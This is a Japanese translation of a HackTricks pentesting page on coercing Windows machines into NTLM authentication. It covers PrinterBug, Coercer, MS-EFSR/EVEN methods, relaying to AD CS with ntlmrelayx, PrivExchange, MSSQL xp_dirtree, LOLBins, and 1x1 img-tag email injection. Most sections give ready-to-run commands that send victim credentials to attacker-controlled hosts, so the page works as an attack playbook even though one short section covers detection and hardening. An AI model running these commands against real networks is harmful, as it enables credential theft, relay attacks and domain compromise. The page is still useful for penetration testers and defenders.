# <span class="translation-source-anchor" id="force-ntlm-privileged-authentication"></span>NTLM特権認証の強制

{{#include ../../banners/hacktricks-training.md}}

## SharpSystemTriggers

[**SharpSystemTriggers**](https://github.com/cube0x0/SharpSystemTriggers)は、サードパーティ製の依存関係を避けるため、MIDLコンパイラを使用してC#で実装された**リモート認証トリガー**の**コレクション**です。

## <span class="translation-source-anchor" id="spooler-service-abuse"></span>スプーラーサービスの悪用

_**Print Spooler**_ サービスが**有効**になっていれば、すでに入手しているAD認証情報を使って、ドメインコントローラーのプリントサーバーに新しい印刷ジョブの**更新**を**要求**し、通知を**任意のシステムに送信するよう指示**できます。\
プリンターが任意のシステムに通知を送信する際には、その**システム**に対して**認証する**必要がある点に注意してください。そのため、攻撃者は _**Print Spooler**_ サービスに任意のシステムへの認証を行わせることができ、その認証には**コンピューターアカウントが使用されます**。

内部では、従来の**PrinterBug**プリミティブが、**`\\PIPE\\spoolss`** 経由で **`RpcRemoteFindFirstPrinterChangeNotificationEx`** を悪用します。攻撃者はまずプリンター／サーバーのハンドルを開き、`pszLocalMachine`に偽のクライアント名を指定します。すると対象のスプーラーは、**攻撃者が制御するホストへ戻る**通知チャネルを作成します。このため、発生するのは直接的なコード実行ではなく、**外向き認証の強制**です。<sup>[[2]](#references)</sup>\
スプーラー自体の**RCE/LPE**をお探しの場合は、[PrintNightmare](printnightmare.md)をご確認ください。このページでは**認証の強制とリレー**に焦点を当てています。

### <span class="translation-source-anchor" id="finding-windows-servers-on-the-domain"></span>ドメイン内のWindowsサーバーを見つける

PowerShellを使ってWindowsホストを一覧表示します。通常、サーバーは最優先のターゲットなので、まずサーバーに注目してください。

```bash
Get-ADComputer -Filter {(OperatingSystem -like "*Windows Server*") -and (Enabled -eq $true)} -Properties DNSHostName |
  Select-Object -ExpandProperty DNSHostName > servers.txt
```

### <span class="translation-source-anchor" id="finding-spooler-services-listening"></span>待ち受け中のスプーラーサービスを見つける

@mysmartlogin（Vincent Le Toux）による[SpoolerScanner](https://github.com/NotMedic/NetNTLMtoSilverTicket)を少し改変したものを使い、Spooler Serviceが待ち受けているか確認します。

```bash
. .\Get-SpoolStatus.ps1
ForEach ($server in Get-Content servers.txt) {Get-SpoolStatus $server}
```

Linuxでは`rpcdump.py`を使い、**MS-RPRN**プロトコルを探すこともできます。

```bash
rpcdump.py DOMAIN/USER:PASSWORD@SERVER.DOMAIN.COM | grep MS-RPRN
```

または、Linuxから**NetExec/CrackMapExec**でホストを素早くテストします。

```bash
nxc smb targets.txt -u user -p password -M spooler
```

スプーラーのエンドポイントが存在するかを確認するだけでなく、**認証強制の対象となる箇所を列挙**したい場合は、**Coercerのスキャンモード**を使います。<sup>[[5]](#references)</sup>

```bash
coercer scan -u user -p password -d domain -t TARGET --filter-protocol-name MS-RPRN
coercer scan -u user -p password -d domain -t TARGET --filter-pipe-name spoolss
```

これは、EPMでエンドポイントが見えても、印刷RPCインターフェイスが登録されていることしか分からないためです。現在の権限であらゆる認証強制メソッドに到達できることや、ホストが利用可能な認証フローを発生させることまでは**保証されません**。

### <span class="translation-source-anchor" id="ask-the-service-to-authenticate-against-an-arbitrary-host"></span>任意のホストに対してサービスに認証させる

[オリジナルのリポジトリからSpoolSampleをコンパイル](https://github.com/leechristensen/SpoolSample)できます。

```bash
SpoolSample.exe <TARGET> <RESPONDERIP>
```

または、Linuxを使っている場合は[**3xocyteのdementor.py**](https://github.com/NotMedic/NetNTLMtoSilverTicket)や[**printerbug.py**](https://github.com/dirkjanm/krbrelayx/blob/master/printerbug.py)を使います。

```bash
python dementor.py -d domain -u username -p password <RESPONDERIP> <TARGET>
printerbug.py 'domain/username:password'@<Printer IP> <RESPONDERIP>
```

**Coercer**を使えば、スプーラーインターフェイスを直接対象にでき、どのRPCメソッドが公開されているかを推測する必要がありません。<sup>[[5]](#references)</sup>

```bash
coercer coerce -u user -p password -d domain -t TARGET -l LISTENER --filter-protocol-name MS-RPRN
coercer coerce -u user -p password -d domain -t TARGET -l LISTENER --filter-method-name RpcRemoteFindFirstPrinterChangeNotificationEx
```

### <span class="translation-source-anchor" id="modern-rpc-over-tcp-callbacks"></span>最新の RPC-over-TCP コールバック

`RpcRemoteFindFirstPrinterChangeNotificationEx` の呼び出しが成功しても、必ず TCP/445 にトラフィックが発生するとは限りません。**Windows 11 22H2 以降では、印刷通信に RPC over TCP が既定で使用されます**; ポリシーまたは `RpcUseNamedPipeProtocol=1` によって復元されない限り、RPC over 名前付きパイプは無効です。したがって、従来の SMB 専用リスナーでは、トリガーが送信されたと報告されても、コールバックを一度も受信しないことがあります。Microsoft の資料では、通常の印刷 RPC には TCP/135（Endpoint Mapper）と動的 RPC ポートが必要とされており、組織はこのポート範囲を制限したり、印刷 RPC 用に固定ポートを選択したりできます。<sup>[[10]](#references)</sup>

現行の **Impacket `ntlmrelayx.py`** には RPC リレーサーバーと簡易 Endpoint Mapper が含まれており、TCP/135 で既定で有効になっています。このサポートは、PrinterBug から AD CS へのチェーンが実証されたことを受け、2025 年 6 月に特にその用途向けにマージされました。これにより、被害ホストが SMB/WebDAV にフォールバックしない場合でも、認証済み RPC コールバックをリレーできます。<sup>[[11]](#references)</sup>

RPC リレー/EPM サポートは、**Impacket 0.13.0 以降**に含まれています。TCP/135 のリスナーが見つからない問題を調査する前に、古いパッケージ版の `ntlmrelayx.py` が実行されていないことを確認してください。ヘルプ出力には、両方の RPC サーバー用スイッチが表示されるはずです。<sup>[[12]](#references)</sup>

```bash
python3 -m pip show impacket | grep '^Version:'
ntlmrelayx.py -h | grep -E -- '--rpc-port|--no-rpc-server'
```

```bash
# Recent Impacket: the RPC/EPM listener starts automatically on TCP/135
# Use --template DomainController instead when coercing a DC
sudo ntlmrelayx.py -t 'http://ca.corp.local/certsrv/certfnsh.asp' \
  --adcs --template Machine -smb2support

# Trigger after the listener is ready; use a name/address reachable by the victim
printerbug.py 'corp.local/user:password'@TARGET ATTACKER_FQDN
```

リレーの出力で `Setting up RPC Server on port 135` と `RPCD: Received connection` を探してください。RPC 呼び出しが想定どおりのエラーを返すのにリスナーに何も届かない場合は、被害ホストの印刷 RPC トランスポートポリシー、アウトバウンドフィルタリング、DNS 解決、および別のプロセスがすでに TCP/135 を使用していないかを確認してください。また、`ntlmrelayx` が `--no-rpc-server` を指定して起動されていないことも確認してください。

### <span class="translation-source-anchor" id="forcing-http-instead-of-smb-with-webclient"></span>WebClient を使って SMB ではなく HTTP を強制する

従来のビルドやポリシーで復元された動作など、現在も**RPC over 名前付きパイプ**を使用しているシステムでは、従来型の PrinterBug によって通常、`\\attacker\share` への**SMB**認証が発生します。これは依然として**認証情報の取得**に利用でき、**HTTP ターゲットへのリレー**や、**SMB 署名がない環境へのリレー**にも利用できます。\
ただし、**SMB から SMB へのリレー**は**SMB 署名**によって阻止されることが多いため、オペレーターは代わりに**HTTP/WebDAV**認証を強制することがあります。これは、前述の RPC-over-TCP の動作に対するフォールバックではありません。

ターゲットで **WebClient** サービスが実行されている場合、Windows が **WebDAV over HTTP** を使用するように、次の形式でリスナーを指定できます。:

```bash
printerbug.py 'domain/username:password'@TARGET 'ATTACKER@80/share'
coercer coerce -u user -p password -d domain -t TARGET -l ATTACKER --http-port 80 --filter-protocol-name MS-RPRN
```

これは、SMB リレーが強制接続で可能かどうかに依存せずに済むため、**`ntlmrelayx --adcs`** やその他の HTTP リレーターゲットと組み合わせる場合に特に有用です。ただし、HTTP/WebDAV 方式を機能させるには、被害ホストで**WebClient が実行されている必要があります**。

### <span class="translation-source-anchor" id="combining-with-unconstrained-delegation"></span>制約なし委任との組み合わせ

攻撃者が[制約なし委任](unconstrained-delegation.md)が構成されたコンピューターを侵害した場合、**プリンターにそのコンピューターへの認証を強制できます**。その後、プリンターのコンピューターアカウントの **TGT** が制約なし委任ホストのメモリにキャッシュされ、攻撃者はこれを取得して[チケットの受け渡し](pass-the-ticket.md)に再利用できます。

### <span class="translation-source-anchor" id="detection-and-hardening-notes"></span>検出と強化に関する注意事項

印刷を行わない DC、PAW、またはサーバーから PrinterBug を取り除く最も確実な方法は、Spooler を停止して無効にすることです。印刷が必要な場合は、コールバック経路の TCP/445 をブロックすれば十分だと考えるのではなく、想定されるすべてのリレー先（SMB サーバー署名、LDAP 署名/チャネルバインディング、AD CS などの HTTP サービスでの EPA）を強化してください。<sup>[[1]](#references)</sup>

```powershell
Stop-Service Spooler -Force
Set-Service Spooler -StartupType Disabled
```

ホストで引き続き**ローカル印刷**が必要な場合は、より限定的な制御として GPO `Computer Configuration → Administrative Templates → Printers → Allow Print Spooler to accept client connections = Disabled`を使用します。これにより、スプーラーがリモートクライアント接続（およびプリンター共有）を受け付けなくなりますが、サービスはローカルで引き続き利用できます。適用後にスプーラーを再起動し、上記の MS-RPRN 到達性チェックを再度行ってください。<sup>[[13]](#references)</sup>

検出では、MS-RPRN UUID `12345678-1234-abcd-ef00-0123456789ab`への認証済み呼び出し、特にローカル以外のコールバック値を伴う opnum 62/65 と、スプーラーホストから直ちに発生するアウトバウンド SMB、HTTP、または RPC 接続を関連付ける必要があります。**インターフェイス UUID/opnum と送信元/宛先の組み合わせ**をベースライン化します。`\PIPE\spoolss`へのアクセスだけでは不十分です。現在の印刷スタックでは、コールバックが RPC over TCP を経由する場合があるためです。<sup>[[1]](#references)[[10]](#references)[[11]](#references)</sup>

## <span class="translation-source-anchor" id="rpc-force-authentication"></span>RPC 認証強制

[Coercer](https://github.com/p0dalirius/Coercer)<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="rpc-unc-path-coercion-matrix-interfacesopnums-that-trigger-outbound-auth"></span>RPC UNC パス強制マトリックス（アウトバウンド認証を引き起こすインターフェイス/opnum）
- MS-RPRN（印刷システムリモートプロトコル）
  - パイプ: \\PIPE\\spoolss
  - UUID の場合：12345678-1234-abcd-ef00-0123456789ab
  - Opnum: 62 RpcRemoteFindFirstPrinterChangeNotification、65 RpcRemoteFindFirstPrinterChangeNotificationEx
  - ツール: PrinterBug / SpoolSample / Coercer<sup>[[1]](#references)[[6]](#references)</sup>
- MS-PAR（印刷システム非同期リモート）
  - パイプ: \\PIPE\\spoolss
  - UUID の場合: 76f03f96-cdfd-44fc-a22c-64950a001209
  - 補足: 同じスプーラーパイプ上の非同期印刷インターフェイス。特定のホストで到達可能なメソッドを列挙するには Coercer を使用します<sup>[[1]](#references)[[6]](#references)</sup>
- MS-EFSR（暗号化ファイルシステムリモートプロトコル）
  - パイプ: \\PIPE\\efsrpc（\\PIPE\\lsarpc、\\PIPE\\samr、\\PIPE\\lsass、\\PIPE\\netlogon 経由でも利用可能）
  - IF UUID: c681d488-d850-11d0-8c52-00c04fd90f7e ; df1941c5-fe89-4e79-bf10-463657acf44d
  - 悪用されることの多い opnum: 0、4、5、6、7、12、13、15、16
  - ツール: PetitPotam<sup>[[1]](#references)[[6]](#references)[[7]](#references)</sup>
- MS-DFSNM（DFS 名前空間管理）
  - パイプ: \\PIPE\\netdfs
  - UUID の場合: 4fc742e0-4a10-11cf-8273-00aa004ae673
  - オペレーション番号: 12 NetrDfsAddStdRoot; 13 NetrDfsRemoveStdRoot
  - ツール: DFSCoerce<sup>[[1]](#references)[[6]](#references)[[8]](#references)</sup>
- MS-FSRVP（ファイル サーバー リモート VSS）
  - パイプ: \\PIPE\\FssagentRpc
  - UUID の場合: a8e0653c-2744-4389-a61d-7373df8b2292
  - オペレーション番号: 8 IsPathSupported; 9 IsPathShadowCopied
  - ツール: ShadowCoerce<sup>[[1]](#references)[[6]](#references)[[9]](#references)</sup>
- MS-EVEN（イベント ログ リモート処理）
  - パイプ: \\PIPE\\even
  - UUID の場合：82273fdc-e32a-18c3-3f78-827929dc23ea
  - Opnum: 9 ElfrOpenBELW
  - ツール: CheeseOunce<sup>[[1]](#references)</sup>

注: これらのメソッドは、UNC パス（例: `\\attacker\share`）を含められるパラメーターを受け取ります。処理時に、Windows はその UNC に対して認証（マシン／ユーザーのコンテキスト）を行うため、NetNTLM のキャプチャまたはリレーが可能になります。\
スプーラーの悪用では、**MS-RPRN opnum 65**が依然として最も一般的で、最も詳しく文書化されているプリミティブです。これは、プロトコル仕様に、サーバーが`pszLocalMachine`で指定されたクライアントに通知チャネルを作成すると明記されているためです。<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="ms-even-elfropenbelw-opnum-9-coercion"></span>MS-EVEN: ElfrOpenBELW（opnum 9）による認証強制
- インターフェイス: \\PIPE\\even 経由の MS-EVEN（IF UUID 82273fdc-e32a-18c3-3f78-827929dc23ea）<sup>[[3]](#references)</sup>
- 呼び出しシグネチャ: ElfrOpenBELW(UNCServerName, BackupFileName="\\\\attacker\\share\\backup.evt", MajorVersion=1, MinorVersion=1, LogHandle)<sup>[[4]](#references)</sup>
- 影響: ターゲットは指定されたバックアップ ログ パスを開こうとし、攻撃者が制御する UNC に対して認証を行います。<sup>[[1]](#references)</sup>
- 実用例: Tier 0 資産（DC/RODC/Citrix など）に NetNTLM を送信させ、その後、AD CS エンドポイント（ESC8/ESC11 のシナリオ）またはその他の特権サービスにリレーします。<sup>[[1]](#references)</sup>

## PrivExchange

`PrivExchange`攻撃は、**Exchange Server の`PushSubscription`機能**に見つかった欠陥によって発生します。この機能により、メールボックスを持つ任意のドメイン ユーザーが、Exchange サーバーに HTTP 経由で任意のクライアント指定ホストへの認証を強制できます。

デフォルトでは、**Exchange サービスは SYSTEM として実行され**、過剰な権限が与えられています（具体的には、2019 年の累積更新プログラム以前は、ドメインに対する**WriteDacl 権限**を持っています）。この欠陥を悪用すると、**LDAP への情報のリレーを可能にし、その後ドメインの NTDS データベースを抽出できます**。LDAPへのリレーが不可能な場合でも、この脆弱性を利用して、ドメイン内の他のホストへリレーし、認証を行うことができます。この攻撃が成功すると、認証済みのドメインユーザーアカウントで、ドメイン管理者にただちにアクセスできます。

## <span class="translation-source-anchor" id="inside-windows"></span>Windows内部から

すでにWindowsマシンに侵入している場合は、次のコマンドを使って、特権アカウントでWindowsにサーバーへ接続させることができます。

### Defender MpCmdRun

```bash
C:\ProgramData\Microsoft\Windows Defender\platform\4.18.2010.7-0\MpCmdRun.exe -Scan -ScanType 3 -File \\<YOUR IP>\file.txt
```

### MSSQL

```sql
EXEC xp_dirtree '\\10.10.17.231\pwn', 1, 1
```

[MSSQLPwner](https://github.com/ScorpionesLabs/MSSqlPwner)

```shell
# Issuing NTLM relay attack on the SRV01 server
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on chain ID 2e9a3696-d8c2-4edd-9bcc-2908414eeb25
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -chain-id 2e9a3696-d8c2-4edd-9bcc-2908414eeb25 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on the local server with custom command
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth ntlm-relay 192.168.45.250
```

または、次の方法も使えます。[https://github.com/p0dalirius/MSSQL-Analysis-Coerce](https://github.com/p0dalirius/MSSQL-Analysis-Coerce)

### Certutil

certutil.exeというLOLBin（Microsoft署名済みバイナリ）を使って、NTLM認証を強制できます。

```bash
certutil.exe -syncwithWU  \\127.0.0.1\share
```

## <span class="translation-source-anchor" id="html-injection"></span>HTMLインジェクション

### <span class="translation-source-anchor" id="via-email"></span>メール経由

侵害したいマシンにログインするユーザーの**メールアドレス**が分かっている場合は、次のような**1x1ピクセルの画像を添付したメール**を送るだけでかまいません。

```html
<img src="\\10.10.17.231\test.ico" height="1" width="1" />
```

被害者がメールを開くと、Windowsは認証を試みます。

### <span class="translation-source-anchor" id="mitm"></span>中間者攻撃

中間者攻撃を実行し、被害者が閲覧するページにHTMLを挿入できる場合は、次のような画像を挿入してみてください。

```html
<img src="\\10.10.17.231\test.ico" height="1" width="1" />
```

## <span class="translation-source-anchor" id="other-ways-to-force-and-phish-ntlm-authentication"></span>NTLM認証を強制・誘導するその他の方法


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

## <span class="translation-source-anchor" id="cracking-ntlmv1"></span>NTLMv1のクラック

[NTLMv1チャレンジをキャプチャできる場合は、こちらでクラック方法を確認してください](../ntlm/index.html#ntlmv1-attack)。\
_NTLMv1をクラックするには、Responderのチャレンジを「1122334455667788」に設定する必要があることを忘れないでください。_



## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Unit 42 – 認証強制の手法は進化し続ける](https://unit42.paloaltonetworks.com/authentication-coercion/)
- [2] [Microsoft – MS-RPRN: RpcRemoteFindFirstPrinterChangeNotificationEx（Opnum 65）](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-rprn/eb66b221-1c1f-4249-b8bc-c5befec2314d)
- [3] [Microsoft – MS-EVEN: EventLogリモート処理プロトコル](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-even/55b13664-f739-4e4e-bd8d-04eeda59d09f)
- [4] [Microsoft – MS-EVEN: ElfrOpenBELW（Opnum 9）](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-even/4db1601c-7bc2-4d5c-8375-c58a6f8fc7e1)
- [5] [p0dalirius – Coercer](https://github.com/p0dalirius/Coercer)
- [6] [p0dalirius – Windows強制認証方式](https://github.com/p0dalirius/windows-coerced-authentication-methods)
- [7] [PetitPotam (MS-EFSR)](https://github.com/topotam/PetitPotam)
- [8] [DFSCoerce (MS-DFSNM)](https://github.com/Wh04m1001/DFSCoerce)
- [9] [ShadowCoerce (MS-FSRVP)](https://github.com/ShutdownRepo/ShadowCoerce)
- [10] [Microsoft – Windows 11 の印刷に関する RPC 接続の更新](https://learn.microsoft.com/en-us/troubleshoot/windows-client/printing/windows-11-rpc-connection-updates-for-print)
- [11] [Fortra Impacket – ntlmrelayx 用 RPC リレーサーバーとエンドポイントマッパー](https://github.com/fortra/impacket/pull/1974)
- [12] [Fortra Impacket 0.13.0 リリース](https://github.com/fortra/impacket/releases/tag/impacket_0_13_0)
- [13] [Microsoft – ポリシー CSP: プリント スプーラーがクライアント接続を受け入れることを許可](https://learn.microsoft.com/en-us/windows/client-management/mdm/policy-csp-admx-printing2)
{{#include ../../banners/hacktricks-training.md}}
